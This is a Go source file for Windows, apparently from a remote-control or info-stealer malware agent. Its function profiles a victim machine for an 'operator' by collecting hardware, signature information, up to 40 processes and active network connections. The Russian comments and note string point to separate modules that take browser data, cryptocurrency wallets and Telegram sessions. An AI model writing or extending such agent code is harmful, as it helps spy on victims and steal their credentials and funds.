//go:build windows

package agent

// Профиль машины для оператора: железо, топ процессов, соединения, ключевые события.
// Не секреты — только обзор; секреты отдельными кнопками.

import (
	"fmt"
	"sort"
	"strings"
)

func profileReport() (map[string]any, error) {
	hw, _ := hardware()
	if sig, err := signatureInfo(); err == nil {
		hw["signature"] = sig
	}
	out := map[string]any{"hardware": hw}

	procs, _ := processes()
	sort.SliceStable(procs, func(i, j int) bool {
		return fmt.Sprint(procs[i]["name"]) < fmt.Sprint(procs[j]["name"])
	})
	if len(procs) > 40 {
		procs = procs[:40]
	}
	out["processes"] = procs

	conns, _ := netstat()
	top := make([]map[string]any, 0, 40)
	for _, c := range conns {
		if c["state"] == "LISTEN" {
			continue
		}
		top = append(top, c)
		if len(top) >= 40 {
			break
		}
	}
	out["connections"] = top
	out["note"] = strings.TrimSpace("обзор; секреты — «Браузеры», «Кошельки», «TG-сессия»")
	return out, nil
}
